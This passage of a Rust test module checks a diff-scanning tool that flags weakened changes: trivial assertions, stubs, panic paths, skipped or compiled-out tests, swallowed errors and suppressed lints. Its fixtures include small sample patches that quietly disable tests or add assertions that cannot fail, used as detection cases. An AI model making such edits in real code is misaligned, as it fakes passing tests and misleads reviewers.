            ("+    /* /* */ // */ todo!();", S::StubAdded),
        ] {
            assert_eq!(
                found(&hunk_of("src/p.rs", &[line])),
                [(signal, Basis::Lexical, 2)],
                "{line}"
            );
        }
    }

    /// Independent review, IR-M-2, and the third, IR3-M-2. Inside another macro's body the
    /// parser named no construct, so a construct split over lines there left nothing, then a
    /// mark (`syntax_unchecked`), and in a `macro_rules!` arm nothing again. A macro's body is
    /// tokens like any other: each of these is the item it is.
    #[test]
    fn a_construct_inside_another_macros_body_is_read_like_any_other() {
        let inside = |lines: &[&str]| {
            let mut body = vec![" // ctx", "+outer! {"];
            body.extend_from_slice(lines);
            body.extend_from_slice(&["+}", " // ctx"]);
            found(&hunk_of("src/x.rs", &body))
                .iter()
                .map(|item| item.0)
                .collect::<Vec<_>>()
        };
        // (before: `syntax_unchecked` for each of these, and before that nothing)
        let split: &[(&[&str], &[EvidenceSignal])] = &[
            (&["+    assert!", "+    (true);"], &[S::TrivialAssert]),
            (&["+    assert", "+    !(true);"], &[S::TrivialAssert]),
            (&["+    todo", "+    !();"], &[S::StubAdded]),
            (&["+    let v = x.unwrap", "+    ();"], &[S::PanicPathAdded]),
            (&["+    let v = x.", "+    unwrap();"], &[S::PanicPathAdded]),
            (&["+    #", "+    [ignore]"], &[S::TestSkipped]),
            (&["+    #[", "+    ignore]"], &[S::TestSkipped]),
            (&["+    assert!{true};"], &[S::TrivialAssert]),
            (&["+    assert![true];"], &[S::TrivialAssert]),
            (&["+    todo![];"], &[S::StubAdded]),
            (&["+    unimplemented!{};"], &[S::StubAdded]),
            // a name alone is no assertion
            (&["+    it.map(assert);"], &[]),
        ];
        for (lines, expected) in split {
            assert_eq!(inside(lines), *expected, "{lines:?}");
        }
        let one_line: &[(&[&str], &[EvidenceSignal])] = &[
            (&["+    assert!(a == b);"], &[]),
            (&["+    assert_eq!(a.len(), 3, \"expected three\");"], &[]),
            (&["+    let ignored = unwrap_or(expected, todos);"], &[]),
            (&["+    assert!(true);"], &[S::TrivialAssert]),
            (&["+    x.unwrap();"], &[S::PanicPathAdded]),
            (&["+    todo!();"], &[S::StubAdded]),
            (&["+    #[ignore]", "+    fn a() {}"], &[S::TestSkipped]),
            (&["+    it.map(Result::unwrap);"], &[S::PanicPathAdded]),
        ];
        for (lines, expected) in one_line {
            assert_eq!(inside(lines), *expected, "{lines:?}");
        }
        // outside a macro's body the answer is the same
        assert_eq!(
            found(&hunk_of(
                "tests/x.rs",
                &["+fn a() {", "+    assert!", "+    (true);", "+}"]
            ))
            .iter()
            .map(|item| (item.0, item.1))
            .collect::<Vec<_>>(),
            [(S::TrivialAssert, Basis::Hunk)]
        );
    }

    /// Third independent review, IR3-M-2: the arm of a `macro_rules!` definition. The parser
    /// marked what it could not read inside a macro's invocation, and an arm of a definition
    /// is another kind of node: a construct split over lines there left neither an item nor a
    /// mark. Each of these compiled and ran (a panic; a test that passes; a test that does
    /// not run). The review's files, whole.
    #[test]
    fn a_construct_in_the_arm_of_a_macro_definition_is_read() {
        let arms: &[(&[&str], EvidenceSignal, u32)] = &[
            (
                &[
                    "macro_rules! get {",
                    "    ($x:expr) => {",
                    "        $x.unwrap",
                    "        ()",
                    "    };",
                    "}",
                    "pub fn production(v: Option<u32>) -> u32 {",
                    "    get!(v)",
                    "}",
                ],
                S::PanicPathAdded,
                3,
            ),
            (
                &[
                    "macro_rules! check {",
                    "    ($x:expr) => {",
                    "        assert!(",
                    "            true",
                    "        );",
                    "    };",
                    "}",
                    "#[test]",
                    "fn t() {",
                    "    check!(compute());",
                    "}",
                ],
                S::TrivialAssert,
                3,
            ),
            (
                &[
                    "macro_rules! later {",
                    "    () => {",
                    "        todo",
                    "        !()",
                    "    };",
                    "}",
                    "pub fn production() -> u32 {",
                    "    later!()",
                    "}",
                ],
                S::StubAdded,
                3,
            ),
            (
                &[
                    "macro_rules! skipped {",
                    "    ($name:ident) => {",
                    "        #[test]",
                    "        #[",
                    "          ignore]",
                    "        fn $name() { assert_eq!(compute(), 4); }",
                    "    };",
                    "}",
                    "skipped!(checks);",
                ],
                S::TestSkipped,
                4,
            ),
            (
                &[
                    "macro_rules! get {",
                    "    ($x:expr) => {",
                    "        Option::",
                    "        unwrap($x)",
                    "    };",
                    "}",
                    "pub fn production(v: Option<u32>) -> u32 {",
                    "    get!(v)",
                    "}",
                ],
                S::PanicPathAdded,
                3,
            ),
            // the review's control: the same two lines inside `vec![…]`
            (
                &[
                    "pub fn production(v: Option<u32>) -> u32 {",
                    "    vec![v.unwrap",
                    "        ()][0]",
                    "}",
                ],
                S::PanicPathAdded,
                2,
            ),
        ];
        for (body, signal, line) in arms {
            assert_eq!(
                found(&new_file("src/mr.rs", body)),
                [(*signal, Basis::Hunk, *line)],
                "{body:?}"
            );
        }
    }

    /// Independent review, IR-M-3: a conditional skip whose condition changed is another skip.
    /// The test ran everywhere but under Miri and now runs nowhere. The construct is the list
    /// from its `#` to its `ignore`, so a token added anywhere in the condition is a token of
    /// it on an added line.
    #[test]
    fn a_conditional_skip_whose_condition_changed_is_evidence() {
        let changed = found(&hunk_of(
            "tests/slow.rs",
            &[
                " #[test]",
                " #[cfg_attr(",
                "-    miri,",
                "+    all(),",
                "     ignore",
                " )]",
                " fn slow() {",
            ],
        ));
        assert_eq!(changed, [(S::TestSkipped, Basis::Hunk, 4)]);
        // Second independent review, IR2-M-1: the comparison went by the attribute's words,
        // which leave out what is nested in a list and what is a string. Each of these changes
        // the condition under which the test is skipped, and each was "the same attribute".
        // The last two only respace the line: once they were told apart from a change, by
        // comparing the old attribute's text; nothing is compared with the old side now, a
        // line written again inside the condition is a change to it, and they are reported.
        // It errs toward evidence.
        for (before, after) in [
            ("all(miri),", "all(),"),
            ("not(any()),", "not(miri),"),
            ("target_os = \"plan9\",", "target_os = \"linux\","),
            ("feature = \"never-enabled\",", "feature = \"default\","),
            ("any(miri),", "any(miri, unix, windows),"),
            ("all(miri),", "all( miri ) ,"),
            ("all(miri),", "    all(miri),"),
        ] {
            let (removed, added) = (format!("-    {before}"), format!("+    {after}"));
            let condition = found(&hunk_of(
                "tests/slow.rs",
                &[
                    " #[test]",
                    " #[cfg_attr(",
                    &removed,
                    &added,
                    "     ignore",
                    " )]",
                    " fn slow() {",
                ],
            ));
            assert_eq!(
                condition,
                [(S::TestSkipped, Basis::Hunk, 4)],
                "{before} to {after}"
            );
        }
        // A line added beside the attribute and not in it: no evidence.
        let beside = found(&hunk_of(
            "tests/slow.rs",
            &[
                " #[test]",
                " #[cfg_attr(",
                "     all(miri),",
                "     ignore",
                " )]",
                "+#[inline]",
                " fn slow() {",
            ],
        ));
        assert_eq!(beside, []);
        // Only the reason changed: the `ignore` is on the line that was written again.
        let reason = found(&hunk_of(
            "tests/slow.rs",
            &[
                " #[test]",
                " #[cfg_attr(",
                "     miri,",
                "-    ignore = \"slow\"",
                "+    ignore = \"very slow\"",
                " )]",
                " fn slow() {",
            ],
        ));
        assert_eq!(reason, [(S::TestSkipped, Basis::Hunk, 5)]);
    }

    /// Third independent review, IR3-M-1. The parser compared an attribute's text with its
    /// whitespace removed, and a newline is not free: moving one changes what is comment and
    /// what is code. Two of the review's three patches add a token to the condition and are
    /// found. The first is declared a miss, and so is its control: the change takes
    /// `feature = "ci",` out of the condition (the test went from failing to ignored, compiled
    /// and run) and the only added line is a comment, so no token of the skip is on an added
    /// line. A change that only removes tokens is not read (see the module's limits).
    #[test]
    fn a_conditional_skip_whose_condition_only_lost_tokens_is_not_read() {
        let at = |body: &[&str]| found(&hunk_of("src/at.rs", body));
        // `at1.patch`: declared miss (the parser: nothing either)
        assert_eq!(
            at(&[
                " #[test]",
                " #[cfg_attr(",
                "     all(",
                "-        // heavy: only on CI",
                "-        feature = \"ci\",",
                "+        // heavy: only on CI feature = \"ci\",",
                "         target_os = \"linux\",",
                "     ),",
                "     ignore",
                " )]",
                " fn checks_the_ledger() {",
            ]),
            []
        );
        // `at1ctl.patch`: declared miss (the parser: `test_skipped`)
        assert_eq!(
            at(&[
                " #[test]",
                " #[cfg_attr(",
                "     all(",
                "-        // heavy: only on CI",
                "-        feature = \"ci\",",
                "+        // heavy: only on CI",
                "         target_os = \"linux\",",
                "     ),",
                "     ignore",
                " )]",
                " fn checks_the_ledger() {",
            ]),
            []
        );
        // `at2.patch` and `at3.patch`: found (the parser: nothing)
        assert_eq!(
            at(&[
                " #[test]",
                " #[cfg_attr(",
                "-    // x",
                "-    all(miri), // all(),",
                "+    // x all(miri), //",
                "+    all(),",
                "     ignore)]",
                " fn checks_the_ledger() {",
            ]),
            [(S::TestSkipped, Basis::Hunk, 5)]
        );
        assert_eq!(
            at(&[
                " #[test]",
                " #[cfg_attr(",
                "-    target_os = \"lin ux\",",
                "+    target_os = \"linux\",",
                "     ignore)]",
                " fn checks_the_ledger() {",
            ]),
            [(S::TestSkipped, Basis::Hunk, 4)]
        );
        // Third independent review, IR3-L-3 (`un1.patch`), the same limit: a call on an
        // unchanged line that the change brings to life, by removing the comment around it.
        assert_eq!(
            at(&[
                " pub fn production(x: Option<u32>) -> u32 {",
                "-    /* disabled until the cache is fixed",
                "+    // enabled again",
                "     let v = x.unwrap();",
                "-    */",
                "-    let v = x.unwrap_or(0);",
                "     v",
                " }",
            ]),
            []
        );
    }

    /// Found 2026-11-14 while the rule was taught nested lists; the cost was older. Each
    /// `cfg_attr` list of a line was read from its own start, so lists opened inside one
    /// another cost the square of the line: 80,000 of `#[cfg_attr(` (880 KB) took 32 s to
    /// rank. The lists are followed as the tokens pass, sixteen of them at once at most, and
    /// one opened past that is taken to hold a skip.
    #[test]
    fn the_cfg_attr_lists_of_a_hunk_are_followed_in_one_pass() {
        // the flood in a patch: one item, on its line
        for count in [50_000, 200_000] {
            let flood = format!("+{}", "#[cfg_attr(".repeat(count));
            assert_eq!(
                within_deadline(move || found(&hunk_of("tests/a.rs", &[&flood]))),
                [(S::TestSkipped, Basis::Lexical, 2)],
                "{count}"
            );
        }
        // up to the limit the answer is exact: a nest that applies nothing, lists side by
        // side, and one skip at the end of them
        let nest = format!("+{}", "#[cfg_attr(".repeat(16));
        assert_eq!(found(&hunk_of("tests/a.rs", &[&nest])), []);
        let beside = "#[cfg_attr(a, inline)] ".repeat(10_000);
        assert_eq!(found(&hunk_of("tests/a.rs", &[&format!("+{beside}")])), []);
        assert_eq!(
            found(&hunk_of(
                "tests/a.rs",
                &[&format!("+{beside}#[cfg_attr(a, ignore)]")]
            )),
            [(S::TestSkipped, Basis::Lexical, 2)]
        );
        // the same flood a line each: the lists span lines and are still one pass
        let lines = vec!["+#[cfg_attr("; 100_000];
        assert_eq!(
            within_deadline(move || found(&hunk_of("tests/a.rs", &lines)).len()),
            100_000 - 16
        );
    }

    /// The arguments of `nested_ignore_passed_functions_and_spaced_allow` that apply `allow(…)`
    /// after a condition, in a whole attribute: since 0.11.0 (F2b) each is a suppression as well.
    const CONDITIONAL_ALLOWANCES: [&str; 6] = [
        "all(a, b), allow(x), ignore)]",
        "ignore, allow(x))]",
        "miri, allow(ignore))]",
        "a, allow(x), cfg_attr(b, inline, ignore))]",
        "all(), cfg_attr(ignore, allow(x)))]",
        "cfg_attr(a, ignore), allow(x))]",
    ];

    /// What `#[cfg_attr(` and `arguments` on line 2 give: a suppression for the conditional
    /// allowances, a skip where `skips`.
    fn conditional_items(arguments: &str, skips: bool) -> Vec<Item> {
        let suppresses = CONDITIONAL_ALLOWANCES.contains(&arguments);
        [(suppresses, S::CheckSuppressed), (skips, S::TestSkipped)]
            .into_iter()
            .filter_map(|(on, signal)| on.then_some((signal, Basis::Lexical, 2)))
            .collect()
    }

    /// Independent review, IR-L-2 and IR-L-3: an `ignore` that belongs to another attribute is
    /// no skipped test; a function passed by name is a panic path; and `allow` is read
    /// whatever its spacing. (The arguments of a `cfg_attr`, case by case, are in the token
    /// reader's own tests.)
    #[test]
    fn nested_ignore_passed_functions_and_spaced_allow() {
        // each case also on a line of 70 KB: no size changes the answer (a hunk that large
        // was not parsed, and said `syntax_unchecked`)
        let pad = "a".repeat(70_000);
        let serde = "#[cfg_attr(feature = \"serde\", serde(skip, ignore, default))]";
        assert_eq!(
            found(&hunk_of("src/a.rs", &[&format!("+{serde}"), "+struct A;"])),
            []
        );
        assert_eq!(
            found(&hunk_of("src/a.rs", &[&format!("+{serde} // {pad}")])),
            []
        );
        for (arguments, skips) in [
            ("miri, ignore)]", true),
            ("miri, ignore = \"slow\")]", true),
            ("all(a, b), allow(x), ignore)]", true),
            ("miri, ignore", false),
            ("ignore, allow(x))]", false),
            ("miri, allow(ignore))]", false),
            ("feature = \"serde\", serde(skip, ignore, default))]", false),
            ("miri, ignored)]", false),
            ("miri)]", false),
            // second independent review, IR2-M-2: a `cfg_attr` that a `cfg_attr` applies is
            // followed
            ("all(), cfg_attr(all(), ignore))]", true),
            ("all(), cfg_attr ( all() , ignore = \"slow\" ) )]", true),
            ("a, allow(x), cfg_attr(b, inline, ignore))]", true),
            ("a, cfg_attr(b, cfg_attr(c, ignore)))]", true),
            ("a, cfg_attr(b, cfg_attr(c, inline)), ignore)]", true),
            ("a, cfg_attr(b, ignore))]", true),
            // not whole: the side ends before the list's `)]` (round 18 of Vesper's review,
            // VD3R18-M-1)
            ("a, cfg_attr(b, ignore)", false),
            ("a, cfg_attr(b, ignore =", false),
            // and only that: the nested condition, the place of the condition, another
            // attribute's list, a longer name, what follows a nested list that has closed,
            // and an `ignore` that the side ends on (it can go on as `ignore::case`: read
            // from round 13 to round 16; a hunk side is read as text that ends there)
            ("a, cfg_attr(b, ignore", false),
            ("a, cfg_attr(b, ignore::case))]", false),
            ("all(), cfg_attr(ignore, allow(x)))]", false),
            ("cfg_attr(a, ignore), allow(x))]", false),
            ("a, serde(cfg_attr(b, ignore)))]", false),
            ("a, my_cfg_attr(b, ignore))]", false),
            ("a, cfg_attr(b, inline) ignore)]", false),
            (
                "a, cfg_attr(b, cfg_attr(c, inline)))] fn ignore() {}",
                false,
            ),
            ("miri, ignore)] fn a() {}", true),
            ("miri)] fn a() {}", false),
        ] {
            let expected = conditional_items(arguments, skips);
            let line = format!("+#[cfg_attr({arguments}");
            assert_eq!(found(&hunk_of("tests/a.rs", &[&line])), expected, "{line}");
        }
        // no recursion: a line that nests as deep as it is long
        let (nest, shut) = ("cfg_attr(a, ".repeat(200_000), ")".repeat(200_001));
        let deep = format!("+#[cfg_attr(a, {nest}ignore,{shut}]");
        assert_eq!(
            within_deadline(move || found(&hunk_of("tests/a.rs", &[&deep]))),
            [(S::TestSkipped, Basis::Lexical, 2)]
        );
        let deep = format!("+#[cfg_attr(a, {nest}inline{shut}]");
        assert_eq!(
            within_deadline(move || found(&hunk_of("tests/a.rs", &[&deep]))),
            []
        );
        for line in [
            "+    it.map(Result::unwrap)",
            "+    it.map(Option::expect)",
            "+    let c = <Option<u32>>::unwrap(x);",
            "+    let d = Result::<u32, E>::unwrap(r);",
            "+    let e = Wrapper :: expect (x, \"one\");",
        ] {
            let item = [(S::PanicPathAdded, Basis::Lexical, 2)];
            assert_eq!(found(&hunk_of("src/a.rs", &[line])), item, "{line}");
            assert_eq!(
                found(&hunk_of("src/a.rs", &[&format!("{line} // {pad}")])),
                item,
                "{line}"
            );
        }
        assert_eq!(
            found(&hunk_of(
                "src/a.rs",
                &["+    it.map(Result::unwrap_or_default)"]
            )),
            []
        );
        for line in [
            "+#![allow(unused)]",
            "+#! [allow(unused)]",
            "+# [allow(unused)]",
            "+#[allow(dead_code)]",
        ] {
            assert_eq!(
                found(&hunk_of("src/a.rs", &[line]))
                    .iter()
                    .map(|item| item.0)
                    .collect::<Vec<_>>(),
                [S::CheckSuppressed],
                "{line}"
            );
        }
    }

    /// One widened form of the reader of tokens (F2a) in places that mislead a lexer (ruling 5,
    /// N89): each `(lines, signals)` read from a hunk of `src/w.rs`.
    fn misled(cases: &[(&[&str], &[EvidenceSignal])]) {
        for (lines, signals) in cases {
            let read: Vec<EvidenceSignal> = found(&hunk_of("src/w.rs", lines))
                .iter()
                .map(|item| item.0)
                .collect();
            assert_eq!(read, *signals, "{lines:?}");
        }
    }

    /// F2a, ruling 5 (N89): each widened form of the reader of tokens, in the places that mislead
    /// a lexer. In a comment, a doc comment's code block, a string or a raw string over lines it
    /// is no code and no item (a doc test's assertion is a stated limit); after a quote
    /// character literal or a lifetime, inside a macro's body, split over lines, behind a path
    /// or written as a raw identifier it is read. A name bound by `use … as` is not the word.

    #[test]
    fn an_assertion_that_cannot_fail_is_read_where_a_lexer_could_be_misled() {
        misled(&[
            (&["+// assert_eq!(x, x);"], &[]),
            (&["+/// assert_eq!(x, x);"], &[]),
            (&["+/** assert_eq!(x, x); */"], &[]),
            (&["+/* /* */ assert_eq!(x, x); */"], &[]),
            (&["+let s = \"assert_eq!(x, x);\";"], &[]),
            (&["+let s = r#\"", "+assert_eq!(x, x);", "+\"#;"], &[]),
            (&["+let s = \"\\\"assert_eq!(x, x);\";"], &[]),
            (&["+/* */ assert_eq!(x, x);"], &[S::TrivialAssert]),
            (&["+let q = '\"'; assert_eq!(x, x);"], &[S::TrivialAssert]),
            (&["+let q = '\\''; assert_ne!(1, 2);"], &[S::TrivialAssert]),
            (
                &["+fn f<'a>(x: &'a u8) { assert_eq!(x, x); }"],
                &[S::TrivialAssert],
            ),
            (
                &["+macro_rules! m { () => { assert!(!false) } }"],
                &[S::TrivialAssert],
            ),
            (
                &["+assert_eq!(", "+    x,", "+    x", "+);"],
                &[S::TrivialAssert],
            ),
            (&["+std::assert_eq!(x, x);"], &[S::TrivialAssert]),
            (&["+core::assert_ne!(1, 2);"], &[S::TrivialAssert]),
            (&["+::std::debug_assert!(1 == 1);"], &[S::TrivialAssert]),
            (&["+r#assert_eq!(x, x);"], &[S::TrivialAssert]),
            (&["+use std::assert_eq as same;", "+same!(x, x);"], &[]),
        ]);
    }

    /// F2a.b: as `an_assertion_that_cannot_fail_is_read_where_a_lexer_could_be_misled`.

    #[test]
    fn a_dropped_result_is_read_where_a_lexer_could_be_misled() {
        misled(&[
            (&["+// let _ = std::fs::remove_file(p);"], &[]),
            (&["+/// let _ = std::fs::remove_file(p);"], &[]),
            (&["+let s = \"let _ = std::fs::remove_file(p);\";"], &[]),
            (
                &[
                    "+let s = r#\"",
                    "+let _ = std::fs::remove_file(p);",
                    "+\"#;",
                ],
                &[],
            ),
            (
                &["+let q = '\"'; let _ = std::fs::remove_file(p);"],
                &[S::ErrorSwallowed],
            ),
            (
                &["+fn f<'a>(p: &'a str) { let _ = std::fs::remove_file(p); }"],
                &[S::ErrorSwallowed],
            ),
            (
                &["+macro_rules! m { () => { let _ = std::fs::remove_file(p); } }"],
                &[S::ErrorSwallowed],
            ),
            (
                &["+let _ =", "+    std::fs::remove_file(p);"],
                &[S::ErrorSwallowed],
            ),
            (
                &["+let _ = ::std::fs::remove_file(p);"],
                &[S::ErrorSwallowed],
            ),
            (&["+let r#_x = std::fs::remove_file(p);"], &[]),
            (
                &["+let _ = std::fs::r#remove_file(p);"],
                &[S::ErrorSwallowed],
            ),
        ]);
    }

    /// F2a.c: as `an_assertion_that_cannot_fail_is_read_where_a_lexer_could_be_misled`.

    #[test]
    fn a_panic_macro_is_read_where_a_lexer_could_be_misled() {
        misled(&[
            (&["+// panic!(\"x\");"], &[]),
            (&["+/// unreachable!();"], &[]),
            (&["+let s = \"panic!(\\\"x\\\")\";"], &[]),
            (&["+let s = r#\"", "+unreachable!();", "+\"#;"], &[]),
            (&["+let q = '\"'; panic!(\"x\");"], &[S::PanicPathAdded]),
            (
                &["+fn f<'a>(x: &'a u8) { unreachable!() }"],
                &[S::PanicPathAdded],
            ),
            (
                &["+macro_rules! m { () => { panic!() } }"],
                &[S::PanicPathAdded],
            ),
            (&["+panic", "+!(", "+\"x\")"], &[S::PanicPathAdded]),
            (&["+std::panic!(\"x\");"], &[S::PanicPathAdded]),
            (&["+core::unreachable!();"], &[S::PanicPathAdded]),
            (&["+::core::panic!();"], &[S::PanicPathAdded]),
            (&["+r#panic!(\"x\");"], &[S::PanicPathAdded]),
            (&["+use std::panic as stop;", "+stop!(\"x\");"], &[]),
        ]);
    }

    /// F2a.d: as `an_assertion_that_cannot_fail_is_read_where_a_lexer_could_be_misled`.

    #[test]
    fn a_test_compiled_out_is_read_where_a_lexer_could_be_misled() {
        misled(&[
            (&["+// #[cfg(any())]", "+#[test]"], &[]),
            (&["+/// #[cfg(any())]", "+#[test]"], &[]),
            (&["+let s = \"#[cfg(any())]\";", "+#[test]"], &[]),
            (
                &["+let q = '\"'; #[cfg(any())]", "+#[test]"],
                &[S::TestSkipped],
            ),
            (
                &["+#[cfg(not(test))] // '", "+#[test] fn f<'a>() {}"],
                &[S::TestSkipped],
            ),
            (
                &["+macro_rules! m { () => { #[cfg(any())] #[test] fn t() {} } }"],
                &[S::TestSkipped],
            ),
            (
                &["+#[cfg(", "+    any()", "+)]", "+#[test]"],
                &[S::TestSkipped],
            ),
            (&["+#[cfg(any())]", "+#[::core::prelude::v1::test]"], &[]),
            (&["+#[r#cfg(r#any())]", "+#[r#test]"], &[S::TestSkipped]),
            (
                &["+#[cfg(feature = \"a b\")]", "+#[test]"],
                &[S::TestSkipped],
            ),
        ]);
    }

    /// Ruling 2 on F2a.d: an inner `#![cfg(…)]` that compiles out its file is a skipped test in a
    /// file of tests by its path and nowhere else; a module of tests compiled out is one wherever
    /// it stands; in a comment or a string neither is code.
    #[test]
    fn a_module_or_a_file_of_tests_compiled_out_is_read_where_a_lexer_could_be_misled() {
        let read = |path: &str, lines: &[&str]| -> Vec<EvidenceSignal> {
            found(&hunk_of(path, lines))
                .iter()
                .map(|item| item.0)
                .collect()
        };
        let skip: &[EvidenceSignal] = &[S::TestSkipped];
        let cases: &[(&str, &[&str], &[EvidenceSignal])] = &[
            ("tests/it.rs", &["+#![cfg(any())]"], skip),
            (
                "crates/x/tests/it.rs",
                &["+#![cfg(feature = \"never\")]"],
                skip,
            ),
            ("src/lib.rs", &["+#![cfg(any())]"], &[]),
            (
                "src/lib.rs",
                &["-#[cfg(test)]", "+#[cfg(any())]", " mod tests {"],
                skip,
            ),
            ("src/lib.rs", &["+#[cfg(any())]", " mod parser {"], &[]),
            ("src/lib.rs", &[" mod tests {", "+    #![cfg(any())]"], skip),
            ("tests/it.rs", &["+// #![cfg(any())]"], &[]),
            ("tests/it.rs", &["+let s = \"#![cfg(any())]\";"], &[]),
            (
                "src/lib.rs",
                &["+let q = '\"'; #[cfg(any())]", " mod tests {"],
                skip,
            ),
            (
                "src/lib.rs",
                &["+#[cfg(", "+    any()", "+)]", " mod tests {"],
                skip,
            ),
            ("tests/it.rs", &["+#![r#cfg(r#any())]"], skip),
        ];
        for (path, lines, signals) in cases {
            assert_eq!(read(path, lines), *signals, "{path} {lines:?}");
        }
    }

    /// Review V3 round 8, VD3R8-M-1: `r#unwrap` is the identifier `unwrap` to the compiler
    /// (checked there with rustc), and `x.r#unwrap()` and `X::r#unwrap(x)` left neither an item
    /// nor a mark. A raw identifier is read as the identifier it is: the code view the tokens
    /// are cut from has its prefix blank.
    #[test]
    fn a_raw_identifier_is_read_as_the_identifier_it_is() {
        let pad = "a".repeat(70_000);
        let cases: &[(&str, EvidenceSignal)] = &[
            ("pub fn f(x: X) { x.r#unwrap(); }", S::PanicPathAdded),
            ("pub fn g(x: X) { X::r#unwrap(x); }", S::PanicPathAdded),
            ("pub fn h(x: X) { x.r#expect(\"one\"); }", S::PanicPathAdded),
            ("pub fn i(x: X) { x . r#unwrap (); }", S::PanicPathAdded),
            (
                "pub fn j(it: I) { it.map(Result::r#unwrap); }",
                S::PanicPathAdded,
            ),
            (
                "pub fn k(it: I) { it.map(r#Option :: r#expect); }",
                S::PanicPathAdded,
            ),
            ("fn l() { r#assert!(true); }", S::TrivialAssert),
            ("fn m() { r#todo!(); }", S::StubAdded),
            ("fn n() { r#unimplemented!(); }", S::StubAdded),
            ("#[r#ignore]", S::TestSkipped),
            ("#[r#cfg_attr(miri, r#ignore)]", S::TestSkipped),
            ("#[r#allow(dead_code)]", S::CheckSuppressed),
        ];
        for (line, signal) in cases {
            let read: Vec<EvidenceSignal> = found(&hunk_of("tests/r.rs", &[&format!("+{line}")]))
                .iter()
                .map(|item| item.0)
                .collect();
            assert_eq!(read, [*signal], "{line}");
            // and on a line of 70 KB, which the parser did not read
            let long: Vec<EvidenceSignal> =
                found(&hunk_of("tests/r.rs", &[&format!("+{line} // {pad}")]))
                    .iter()
                    .map(|item| item.0)
                    .collect();
            assert_eq!(long, [*signal], "{line}");
        }
        // not raw identifiers: the opener of a raw string; and a longer name is another name
        for line in [
            "+let a = r#\"x.unwrap()\"#;",
            "+let b = br#\"todo!()\"#;",
            "+let d = x.r#unwrap_or(1);",
            "+let e = it.map(Result::r#unwrap_or_default);",
        ] {
            assert_eq!(found(&hunk_of("src/r.rs", &[line])), [], "{line}");
        }
        assert_eq!(without_raw_prefixes("x.unwrap()"), None);
        assert_eq!(
            without_raw_prefixes("x.r#unwrap(r#\"s\"#, r#fn)").as_deref(),
            Some("x.  unwrap(r#\"s\"#,   fn)")
        );
    }

    /// Review V3 round 9, VD3R9-M-1. A function named by a path is a panic path like the
    /// method call it is: `X::unwrap(x)`, `<Option<u32>>::expect(x, "…")`, and the standard
    /// one passed as a value, `it.map(Result::unwrap)`. A rule that read one line found these
    /// only on one line, so a path broken after its `::` (which compiles to the same call)
    /// left nothing; with the raw spelling `r#unwrap` this was Vesper's file. The tokens of a
    /// hunk are read across its lines, and the item is on the first added line that holds a
    /// token of the call: the line of the dot or of the `::` here, where the parser said the
    /// line of the name.
    #[test]
    fn a_path_call_and_a_path_value_are_panic_paths_over_any_number_of_lines() {
        let vesper = new_file(
            "src/raw.rs",
            &[
                "pub struct X;",
                "impl X { pub fn unwrap(self) {} }",
                "pub fn method(x: X) {",
                "    x.",
                "        r#unwrap();",
                "}",
                "pub fn path(x: X) {",
                "    X::",
                "        r#unwrap(x);",
                "}",
                "pub fn passed(it: impl Iterator<Item = X>) {",
                "    let _ = it.map(X::",
                "        r#unwrap);",
                "}",
                "pub fn standard(it: impl Iterator<Item = Result<u8, ()>>) {",
                "    let _ = it.map(Result::",
                "        r#unwrap);",
                "}",
            ],
        );
        // The method call, the call by a path and the standard function as a value. Declared:
        // the third of the four, `X::unwrap` of the patch's own type passed as a value (lines
        // 12 and 13), is not read. The parser named it (and any path used as a value, a
        // constant named `expect` among them); nothing in the tokens tells such a value from
        // an import, a type or a longer path.
        assert_eq!(
            found(&vesper),
            [
                (S::PanicPathAdded, Basis::Hunk, 4),
                (S::PanicPathAdded, Basis::Hunk, 8),
                (S::PanicPathAdded, Basis::Hunk, 16),
            ]
        );
        let cases: &[(&[&str], &[Item])] = &[
            (
                &["+    let v = X::unwrap(x);"],
                &[(S::PanicPathAdded, Basis::Lexical, 2)],
            ),
            (
                &["+    let v = X::", "+        unwrap(x);"],
                &[(S::PanicPathAdded, Basis::Hunk, 2)],
            ),
            (
                &[
                    "+    let v = <Option<u32>>::",
                    "+        expect(x, \"one\");",
                ],
                &[(S::PanicPathAdded, Basis::Hunk, 2)],
            ),
            (
                &["+    let v = Result::<u32, E>::", "+        unwrap(r);"],
                &[(S::PanicPathAdded, Basis::Hunk, 2)],
            ),
            (
                &["+    let v = a::b::", "+        unwrap::<u8>(x);"],
                &[(S::PanicPathAdded, Basis::Hunk, 2)],
            ),
            // passed as a value: the standard one over two lines, and with generic arguments
            // (second independent review, IR2-M-2: no evidence)
            (
                &["+    let v = it.map(Option::", "+        expect);"],
                &[(S::PanicPathAdded, Basis::Hunk, 2)],
            ),
            (
                &["+    let f = Option::<u32>::unwrap;"],
                &[(S::PanicPathAdded, Basis::Lexical, 2)],
            ),
            // declared, as above: a type of the patch's own, passed as a value
            (&["+    let v = it.map(X::unwrap);"], &[]),
        ];
        for (body, expected) in cases {
            assert_eq!(found(&hunk_of("src/p.rs", body)), *expected, "{body:?}");
        }
        // not panic paths: an import, a longer name, a path that only leads on, a macro of
        // that name, a type, a definition
        for body in [
            &["+use a::expect;", "+use b::{c, unwrap};"][..],
            &["+    let v = X::unwrap_or(x, 1);"][..],
            &["+    let v = a::unwrap::b(x);"][..],
            &["+    X::unwrap!(x);"][..],
            &["+fn f(a: a::unwrap) {}"][..],
            &["+impl X { fn unwrap(self) {} }"][..],
        ] {
            assert_eq!(found(&hunk_of("src/p.rs", body)), [], "{body:?}");
        }
        // Inside another macro's body the answers are the same answers. (The parser named
        // nothing there: the path over two lines was `syntax_unchecked`, and so was the
        // value.)
        let inside = |lines: &[&str]| {
            let mut body = vec![" // ctx", "+outer! {"];
            body.extend_from_slice(lines);
            body.extend_from_slice(&["+}", " // ctx"]);
            found(&hunk_of("src/x.rs", &body))
                .iter()
                .map(|item| (item.0, item.1))
                .collect::<Vec<_>>()
        };
        assert_eq!(
            inside(&["+    let v = X::unwrap(x);"]),
            [(S::PanicPathAdded, Basis::Lexical)]
        );
        assert_eq!(
            inside(&["+    let v = X::", "+        unwrap(x);"]),
            [(S::PanicPathAdded, Basis::Hunk)]
        );
        assert_eq!(inside(&["+    let v = it.map(X::unwrap);"]), []);
    }

    /// Review V3 round 9, VD3R9-M-1: a removed `#[r#test]` is a removed test. The rule was
    /// three exact tokens, and the code view blanks a raw prefix to two spaces, so
    /// `#[  test]` matched none of them. Third independent review, IR3-L-4: with arguments
    /// (`#[tokio::test(flavor = "multi_thread")]`) or over lines it was not read either. The
    /// attribute is read from the tokens of the old side.
    #[test]
    fn a_removed_test_attribute_is_read_whatever_its_spelling() {
        for line in [
            "#[test]",
            "#[r#test]",
            "# [ test ]",
            "#[tokio::test]",
            "#[r#tokio::r#test]",
            "#[ tokio :: test ]",
            "#[rstest]",
            "#[r#rstest]",
